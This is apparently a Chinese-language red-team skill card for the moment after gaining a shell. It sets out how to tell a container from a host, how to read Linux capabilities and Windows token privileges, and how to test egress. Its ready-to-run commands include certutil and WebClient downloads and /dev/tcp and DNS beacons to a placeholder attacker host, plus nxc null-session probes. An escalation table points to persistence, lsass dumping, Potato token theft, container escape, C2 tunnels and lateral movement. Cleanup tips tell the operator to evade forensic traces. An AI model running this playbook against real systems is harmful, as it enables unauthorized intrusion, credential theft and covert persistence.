---
name: host-identity-boundary
aliases: ["刚上线不知道该往哪走", "容器里还是宿主机", "whoami出来权限挺大"]
description: >-
  刚拿到 shell 的第一张卡。触发：回显是 www-data/apache/nginx、iis apppool、nt authority\network service，
  uname 出来一个内核版本、pid 1 不是 systemd、whoami /priv 打出一屏权限、
  下一步不知道该走提权还是走横向。产出：一行结论「容器还是宿主机 / 权限级别 / 有没有 SeImpersonate·SeDebug / 能否出网」。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - host coverage（host-post-exploit 的 coverage 队列与 done/blocked 口径）
  - 容器判定（container-postexploitation / container-escape-assessment 的判定段）
  - whoami /priv 权限映射与管理员令牌过滤判定
  - nxc 三连（smb 空认证 / --shares / --loggedon-users）
version: 1.0.0
---

# 主机身份与边界判定

## 一、触发信号

- 回显用户名命中：`www-data` `apache` `nginx` `tomcat` `iis apppool\defaultapppool` `nt authority\network service` `nt authority\system`
- `hostname` 是 12 位小写十六进制（容器默认短 ID）、`ip-10-0-x-x`（AWS）、`vm-xx`（阿里云）、`*-pod*`
- `uname -r` 出来 3.x–6.x；`/proc/1/comm` 是 `tini` `dumb-init` `node` `java` `python` `nginx`
- `whoami /priv` 打出 `SeImpersonatePrivilege` `SeDebugPrivilege` `SeTcbPrivilege` `SeBackupPrivilege`
- `whoami /groups` 里出现 `Mandatory Label\High Mandatory Level` 或 `System Mandatory Level`
- 出网测试的返回码：`curl -m 5` → `curl: (28)` 超时 / `(7)` 拒绝；`nc -z -w3` → 退出码 1；`ping` → `100% packet loss`
- `nxc smb <TARGET> -u '' -p ''` 的返回：`STATUS_LOGON_FAILURE`（IPC$ 已握上手）/ `STATUS_ACCESS_DENIED` / `ERROR_BAD_NETPATH`（网络不通）
- `ip a` 只有 `eth0`（MAC `02:42:ac:11:xx:xx`）+ `lo`；`ss -lntp` 只有一个业务端口

## 二、判据

| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed`（容器） | 三条独立证据里 **≥2 条**成立：`/.dockerenv` 存在、`/proc/1/cgroup` 或 `/proc/self/mountinfo` 出现 `docker/kubepods/lxc/containerd`、pid 1 不是 `systemd`/`init` | 容器类型 + 落到宿主机还缺什么（sock / SYS_ADMIN / 挂载） |
| `confirmed`（Linux 宿主机 root） | `id -u`=0 **且** 上述三条容器证据全不成立 **且** pid 1 是 `systemd`/`init` | 真 root，可落 PAM/systemd |
| `confirmed`（Windows 管理员） | `whoami /groups` 出现 `Mandatory Label\High Mandatory Level`，或 `BUILTIN\Administrators` 在 `whoami /all` 里状态为 `Group used for deny only`=否；`SeDebugPrivilege` 出现且 `State` 为 `Enabled` | High IL + SeDebug = 离 SYSTEM 只差一次令牌窃取 |
| `unverified` | 只命中一条容器证据（例如只有 overlay 挂载——宿主机跑容器/嵌套 docker 也会这样）；`whoami /priv` 只抄了名字没看 `State` 列；只在 webshell 里跑过 `id` 没看 `/proc/1` | 只进台账，不写报告 |
| `hint` | 出网测试超时但没区分「DNS 不通」与「TCP 不通」（结论完全不同）；端口只看到一个（反代后面还有 pod 时也只露一个） | 记线索与来源命令 |
| `false-positive` | `hostname` 12 位 hex 就判容器（可以手改）；`/.dockerenv` 存在就判容器（宿主机上能伪造，必须配 cgroup/mountinfo）；有 `SeImpersonatePrivilege` 就记「已 SYSTEM」（IIS 应用池默认就有，还差一次 Potato）；`nxc` 报 `STATUS_LOGON_FAILURE` 就判「网络不通」（IPC$ 已经通了） | 记排除原因 |

硬门槛：**容器判定两条独立证据，权限判定必须看 `State` 与 IL**；任何一条只命中单点就降一档记。

## 三、命令

### 3.1 Linux：三证据打点 + 权限级别

```bash
# 一屏拿全，score>=2 判容器
c=0
[ -f /.dockerenv ] && { echo "E1 dockerenv"; c=$((c+1)); }
grep -qaE 'docker|kubepods|lxc|containerd|garden|podman' /proc/1/cgroup 2>/dev/null && { echo "E2 cgroup"; c=$((c+1)); }
grep -qaE '(overlay|/docker/|kubepods)' /proc/self/mountinfo 2>/dev/null && { echo "E3 mountinfo"; c=$((c+1)); }
P1=$(cat /proc/1/comm 2>/dev/null); case "$P1" in systemd|init) ;; *) echo "E4 pid1=$P1"; c=$((c+1));; esac
echo "score=$c  verdict=$( [ $c -ge 2 ] && echo CONTAINER || echo HOST )"

id; id -u; hostname; hostname -I 2>/dev/null; uname -a; cat /etc/os-release | head -3
cat /proc/self/status | grep -E 'CapEff|CapBnd|NoNewPrivs|Seccomp'
grep -E 'Cap(Eff|Bnd)' /proc/self/status | awk '{print $2}' | xargs -I{} sh -c 'command -v capsh >/dev/null && capsh --decode={} || echo {}'
ps -eo pid,ppid,user,comm --sort=pid | head -15
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
cat /proc/1/root/etc/hostname 2>/dev/null && echo "<- 能读就是同 namespace"
sudo -n -l 2>/dev/null || sudo -l 2>/dev/null
```

### 3.2 Windows：权限与令牌

```powershell
whoami; whoami /priv; whoami /groups; whoami /all
whoami /groups | Select-String -Pattern 'Mandatory Label'
[CmdletBinding()] param()
Get-CimInstance Win32_ComputerSystem | Select-Object Manufacturer,Model,NumberOfLogicalProcessors
Get-CimInstance Win32_BIOS | Select-Object Manufacturer,SMBIOSBIOSVersion
systeminfo | Select-String -Pattern 'Hyper-V|System Model|OS Name|OS Version'
# 32 位进程看 64 位令牌会缺项，用 Sysnative 复核
& "$env:windir\Sysnative\whoami.exe" /priv
# 谁能本地登录 / 谁是管理员
net localgroup administrators
net user
qwinsta 2>$null
```

### 3.3 出网（三测：DNS / TCP / HTTP，缺一不可）

```bash
getent hosts <COLLAB> || nslookup <COLLAB> 2>/dev/null | tail -3
timeout 5 bash -c 'cat < /dev/null > /dev/tcp/<COLLAB>/443' && echo TCP-443-OK || echo TCP-443-FAIL
curl -m 5 -sS -o /dev/null -w 'http=%{http_code}\n' http://<COLLAB>/probe
curl -m 5 -sS -o /dev/null -w 'https=%{http_code}\n' https://<COLLAB>/probe
curl -m 5 -sS -o /dev/null -w 'vps=%{http_code}\n' http://<VPS>/probe    # 第二个目标：区分「只有 <COLLAB> 通」与「整体可出网」
nslookup "$(date +%s).<COLLAB>" 2>/dev/null | tail -4     # 只放 DNS 的环境靠这条活
command -v curl wget nc ncat socat python3 perl openssl 2>/dev/null
env | grep -iE 'http_proxy|https_proxy|no_proxy'
```

```powershell
Test-NetConnection <COLLAB> -Port 443 -InformationLevel Quiet
(New-Object Net.WebClient).DownloadString('http://<COLLAB>/probe')
certutil -urlcache -split -f http://<COLLAB>/probe $env:TEMP\probe.bin; certutil -urlcache * delete
nslookup "$([guid]::NewGuid().ToString('N').Substring(0,8)).<COLLAB>"
netsh winhttp show proxy
```

### 3.4 nxc 三连（判定「网络通不通 / 匿名能否进 / 谁在线」）

```bash
nxc smb <TARGET> -u '' -p ''                          # 空认证：区分 LOGON_FAILURE / ACCESS_DENIED / BAD_NETPATH
nxc smb <TARGET> -u '' -p '' --shares                  # 匿名共享
nxc smb <TARGET> -u '' -p '' --loggedon-users          # 需管理员，失败本身就是结论
nxc smb <TARGET> -u '<USER>' -p '<PASS>' --local-group
nxc winrm <TARGET> -u '<USER>' -p '<PASS>'
nxc ssh  <TARGET> -u '<USER>' -p '<PASS>'
nxc ldap <TARGET> -u '' -p '' --query "(objectClass=domain)" "*"
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| Linux 真 root，要长期在 | 落 SSH key + cron 双路 | `linux-persistence` |
| Linux 低权，`sudo -l` 有 systemctl/tee/vi | 走 sudo 白名单到 root | `linux-lpe` |
| Windows Medium + `SeImpersonate` | Potato 家族 / 令牌窃取 | `windows-lpe` |
| Windows High + `SeDebug` Enabled | lsass 转储 | `host-credential-harvest` |
| 容器内且有 docker.sock / SYS_ADMIN | 逃逸到宿主 | `k8s-container-escape` |
| 容器内无逃逸面 | 转 Web/DB 面继续 | `host-credential-harvest` |
| HTTP/HTTPS 能出 | 建 suo5/chisel 隧道 | `tunnel-c2` |
| 只有 DNS 能出 | DNS 隧道 | `tunnel-c2` |
| 一条出站都不通 | 只能走已有入口（Web/DB/共享） | `internal-pivot-scan` |
| 拿到任何可用凭据 | 打下一台 | `lateral-movement` |
| 主机在域里（`systeminfo` 有 Domain） | 域面展开 | `ad-domain-dominance` |
| 主机在云上（元数据可达） | 取 AK/SK | `cloud-iam-privesc` |
| 边界判完仍不知道往哪走 | 先画内网 | `host-topology-recon` |

## 五、常见假阴性

1. **cgroup v2 误判**：内核 ≥5.8 时 `/proc/1/cgroup` 只有一行 `0::/`，按 v1 逻辑扫 `docker` 会判成「宿主机」。必须看 `/proc/self/mountinfo` 里的 `- cgroup2` 与 `overlay`。
2. **容器里 pid 1 是 systemd**（`systemd-in-container`、privileged pod、`--init` 定制镜像）→ pid1 证据单独不成立，必须配 cgroup / mountinfo 才能否掉容器。
3. **32 位进程读 64 位令牌缺项**：`whoami /priv` 在 WOW64 下看不到 `SeTcbPrivilege` 等项，误判「没有特权」。用 `C:\Windows\Sysnative\whoami.exe` 复核。
4. **只测 HTTP 就判「出不去」**：目标常常只放 DNS 或只放 443 出。三测（DNS/TCP/HTTP）都做，缺一条结论就不成立。
5. **`nxc` 报 `ERROR_BAD_NETPATH` 就判不可达**：445 被本地防火墙拦但 135/5985/22 通是很常见的组合，换端口再测。
6. **webshell 被 `disable_functions` 阉割**：`proc_open`/`shell_exec` 全禁时 `/proc/1/comm` 读不到，那不是「没有容器」，是「读不到」，按 `unverified` 记。
7. **Mac/容器内 `hostname -I` 返回空**：不等于没网卡，`ip -4 addr` 才是准的。

## 六、清理与留痕

- 本卡几乎全是只读动作；唯一会留痕的是出网探测：`curl`/`certutil`/`nslookup` 会在目标 `access.log`、代理日志、DNS 日志里留一条带 `<COLLAB>` 的记录。测试前把 `<COLLAB>` 换成一次性域名，交付时登记该域名与时间窗。
- `certutil -urlcache` 会在 `%LOCALAPPDATA%\Microsoft\Windows\INetCache` 落缓存，收工前 `certutil -urlcache * delete`。
- `nxc` 空认证会在目标 Security 留 4624/4625 类型 3 登录，属正常噪声；别用真名账号做空认证测试。
- 不落文件：需要多行就在本地拼成一行 `sh -c '...'` 发过去，别在目标上写脚本。
- 判定结论与命令输出一起落库（`redteam_asset_test` 的 `test` 字段），报告只收 `confirmed` 那两档。

## 七、与相邻卡分工

本卡只回答「我是谁、在哪个边界里、能否出网」；查凭据归 `host-credential-harvest`，画网段归 `host-topology-recon`，往上抬权归 `linux-lpe` / `windows-lpe`。
